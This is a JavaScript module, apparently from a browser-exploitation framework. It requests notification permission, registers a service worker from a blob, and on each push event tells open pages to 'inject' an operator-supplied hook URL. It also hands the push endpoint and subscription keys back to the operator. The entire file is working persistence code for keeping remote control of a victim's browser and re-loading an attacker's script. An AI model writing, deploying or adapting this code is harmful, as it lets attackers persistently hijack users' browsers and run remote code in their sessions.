// Subscribe to push notifications and inject hook on push events
(async function(args, report) {
  var appServerKey = (args && args.app_server_key) || '';
  var hookUrl = (args && args.hook_url) || '';
  var swScope = (args && args.scope) || '/';

  if (!('serviceWorker' in navigator) || !('PushManager' in window)) {
    return { success: false, error: 'Push API not supported' };
  }

  var permission = Notification.permission;

  if (permission === 'denied') {
    return {
      success: false,
      error: 'Notification permission denied by user',
      permission: 'denied',
      timestamp: Date.now()
    };
  }

  if (permission === 'default') {
    try {
      permission = await Notification.requestPermission();
    } catch(e) {
      try {
        permission = await new Promise(function(resolve) {
          Notification.requestPermission(function(result) { resolve(result); });
        });
      } catch(e2) {
        return {
          success: false,
          error: 'Permission request failed: ' + e2.message,
          timestamp: Date.now()
        };
      }
    }
    if (permission !== 'granted') {
      return {
        success: false,
        error: 'Notification permission not granted',
        permission: permission,
        timestamp: Date.now()
      };
    }
  }

  var registration;
  try {
    registration = await navigator.serviceWorker.getRegistration(swScope);
  } catch(e) {}

  if (!registration) {
    var swCode = [
      'var HOOK_URL = ' + JSON.stringify(hookUrl) + ';',
      '',
      'self.addEventListener("install", function(e) {',
      '  self.skipWaiting();',
      '});',
      '',
      'self.addEventListener("activate", function(e) {',
      '  e.waitUntil(clients.claim());',
      '});',
      '',
      'self.addEventListener("push", function(e) {',
      '  var data = {};',
      '  try { data = e.data ? e.data.json() : {}; } catch(ex) {',
      '    try { data = { body: e.data.text() }; } catch(ex2) {}',
      '  }',
      '',
      '  var title = data.title || "Update";',
      '  var options = {',
      '    body: data.body || "New content available",',
      '    icon: data.icon || undefined,',
      '    data: data',
      '  };',
      '',
      '  e.waitUntil(',
      '    self.registration.showNotification(title, options).then(function() {',
      '      return self.clients.matchAll({ type: "window" });',
      '    }).then(function(clientList) {',
      '      if (HOOK_URL && clientList.length > 0) {',
      '        clientList.forEach(function(client) {',
      '          client.postMessage({ type: "inject", url: HOOK_URL });',
      '        });',
      '      }',
      '    })',
      '  );',
      '});',
      '',
      'self.addEventListener("notificationclick", function(e) {',
      '  e.notification.close();',
      '  var target = e.notification.data && e.notification.data.url ? e.notification.data.url : "/";',
      '  e.waitUntil(',
      '    self.clients.matchAll({ type: "window" }).then(function(clientList) {',
      '      for (var i = 0; i < clientList.length; i++) {',
      '        if (clientList[i].url === target && "focus" in clientList[i]) {',
      '          return clientList[i].focus();',
      '        }',
      '      }',
      '      if (self.clients.openWindow) {',
      '        return self.clients.openWindow(target);',
      '      }',
      '    })',
      '  );',
      '});'
    ].join('\n');

    try {
      var blob = new Blob([swCode], { type: 'application/javascript' });
      var swUrl = URL.createObjectURL(blob);
      registration = await navigator.serviceWorker.register(swUrl, { scope: swScope });

      await new Promise(function(resolve) {
        if (registration.active) { resolve(); return; }
        var sw = registration.installing || registration.waiting;
        if (!sw) { resolve(); return; }
        sw.addEventListener('statechange', function() {
          if (sw.state === 'activated') resolve();
        });
        setTimeout(resolve, 5000);
      });
    } catch(e) {
      return {
        success: false,
        error: 'SW registration failed: ' + e.message,
        timestamp: Date.now()
      };
    }
  }

  try {
    var existing = await registration.pushManager.getSubscription();
    if (existing) {
      return {
        success: true,
        existed: true,
        endpoint: existing.endpoint,
        keys: {
          p256dh: existing.getKey ? btoa(String.fromCharCode.apply(null, new Uint8Array(existing.getKey('p256dh')))) : null,
          auth: existing.getKey ? btoa(String.fromCharCode.apply(null, new Uint8Array(existing.getKey('auth')))) : null
        },
        scope: registration.scope,
        permission: permission,
        timestamp: Date.now()
      };
    }

    var subscribeOptions = { userVisibleOnly: true };

    if (appServerKey) {
      var rawKey = appServerKey;
      var padding = (4 - (rawKey.length % 4)) % 4;
      rawKey += '='.repeat(padding);
      rawKey = rawKey.replace(/-/g, '+').replace(/_/g, '/');
      var decoded = atob(rawKey);
      var uint8 = new Uint8Array(decoded.length);
      for (var i = 0; i < decoded.length; i++) {
        uint8[i] = decoded.charCodeAt(i);
      }
      subscribeOptions.applicationServerKey = uint8;
    }

    var subscription = await registration.pushManager.subscribe(subscribeOptions);

    return {
      success: true,
      existed: false,
      endpoint: subscription.endpoint,
      keys: {
        p256dh: subscription.getKey ? btoa(String.fromCharCode.apply(null, new Uint8Array(subscription.getKey('p256dh')))) : null,
        auth: subscription.getKey ? btoa(String.fromCharCode.apply(null, new Uint8Array(subscription.getKey('auth')))) : null
      },
      scope: registration.scope,
      permission: permission,
      timestamp: Date.now()
    };
  } catch(e) {
    return {
      success: false,
      error: 'Push subscription failed: ' + e.message,
      scope: registration.scope,
      permission: permission,
      timestamp: Date.now()
    };
  }
})
